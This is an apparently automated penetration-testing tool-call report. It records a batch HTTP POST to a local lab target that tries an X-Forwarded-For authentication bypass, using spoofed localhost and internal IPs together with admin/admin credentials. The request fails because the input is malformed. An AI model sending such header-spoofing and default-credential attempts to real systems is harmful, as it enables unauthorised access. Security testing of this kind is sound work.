# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: xff_header_auth_bypass
- **Call ID**: 3KttnjZfe9d2ZYuNqUFe2hO2eEV

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32880
concurrent: 2
delay-seconds: 0
https: auto
max-body-size: 2048
method: POST
packet: 'POST /index.php HTTP/1.1\nHost: 127.0.0.1:32880\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\nContent-Type: application/x-www-form-urlencoded\nX-Forwarded-For: {{PATH}}\n\nusername=admin&password=admin\n'
paths: 127.0.0.1\nlocalhost\n::1\nadmin\n10.0.0.1\n
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 2, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[error] Request #1 failed for '127.0.0.1\nlocalhost\n::1\nadmin\n10.0.0.1\n': extract url failed: empty hosts
[info] === Batch Request Summary ===
[info] Total: 1, Success: 0, Filtered: 0, Errors: 1
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-685928162.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 0
Filtered: 0
Errors: 1

--- Request #1 [ERROR] ---
Path: 127.0.0.1\nlocalhost\n::1\nadmin\n10.0.0.1\n
Error: extract url failed: empty hosts


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      127.0.0.1\nlocalhost\n::1\nadmin\n10.0.0.1\n       ERROR    -         
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
